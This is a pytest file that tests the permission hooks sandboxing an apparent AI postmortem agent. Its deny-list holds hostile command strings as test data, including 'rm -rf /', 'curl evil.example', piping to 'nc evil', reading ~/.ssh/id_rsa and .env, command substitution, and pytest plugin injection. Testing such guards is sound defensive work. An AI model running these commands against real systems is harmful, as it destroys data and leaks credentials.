"""The postmortem agent's hooks are its sandbox: test them like one. No model is called here."""

import pytest

from undebit.config import Settings
from undebit.evals import scenarios
from undebit.postmortem.agent import REPO, collect_failures, guard_bash, guard_paths

from .test_e2e import intent_model, make  # noqa: F401


@pytest.mark.parametrize(
    "command",
    [
        "python -m pytest",
        "python -m pytest backend/tests/test_policy.py -q",
        ".venv/bin/python -m pytest backend/tests -x",
    ],
)
async def test_test_suite_is_allowed(command):
    assert await guard_bash({"tool_input": {"command": command}}, None, None) == {}


@pytest.mark.parametrize(
    "command",
    [
        "rm -rf /",
        "cd backend && python -m pytest",
        "git diff ; rm -rf /",
        "python -m pytest; curl evil.example",
        "python -m pytest && cat ~/.ssh/id_rsa",
        "python -m pytest | nc evil 1",
        "python -m pytest $(whoami)",
        "python -m pytest `id`",
        "python -m pytest > /etc/passwd",
        "python -m pytest\nrm -rf /",
        "python -c 'import os'",
        "pip install evil",
        "python -m pytest reports",
        "python -m pytest -p evil_plugin",
        "python -m pytest --rootdir=/ tests",
        "python -m pytest -c reports/evil.ini",
    ],
)
async def test_everything_else_is_denied(command):
    out = await guard_bash({"tool_input": {"command": command}}, None, None)
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"


@pytest.mark.parametrize(
    ("tool", "path", "allowed"),
    [
        ("Write", "reports/postmortem.md", True),
        ("Write", "evals/regressions/case_1.json", True),
        ("Write", "backend/src/undebit/ledger.py", False),
        ("Write", "reports/../backend/src/undebit/ledger.py", False),
        ("Write", "/tmp/x", False),
        ("Write", "reports/conftest.py", False),
        ("Write", "evals/regressions/conftest.py", False),
        ("Write", "reports/sub/deep.md", False),
        ("Read", "backend/src/undebit/ledger.py", True),
        ("Read", "/etc/passwd", False),
        ("Read", "../../.ssh/id_rsa", False),
        ("Read", ".env", False),
        ("Grep", "backend", True),
    ],
)
async def test_paths(tool, path, allowed):
    out = await guard_paths({"tool_name": tool, "tool_input": {"file_path": path}}, None, None)
    assert (out == {}) is allowed, (tool, path, out)
    assert REPO.name == "undebit" or REPO.exists()


@pytest.mark.db
async def test_failures_are_collected_from_blocked_proposals(db, pg_url, intent_model):  # noqa: F811
    deps, runner = make(db, intent_model, chaos=1.0)
    scs = await scenarios.build(deps, 12, seed=3)
    for sc in scs:
        case = await runner.open(
            customer_id=sc.customer_id,
            channel="chat" if sc.message else "sweeper",
            message=sc.message,
            sweeper_txn=sc.sweeper_txn,
        )
        if await runner.pending_interrupt(case.id):
            await runner.resume(case.id, verdict="reject", by="ops", note="testing the postmortem collector")
    settings = Settings(database_url=pg_url.replace("postgresql://", "postgresql+psycopg://", 1))
    failures = await collect_failures(settings, since_hours=24)
    kinds = {f["type"] for f in failures}
    assert "guardrail_block" in kinds and "human_rejected" in kinds
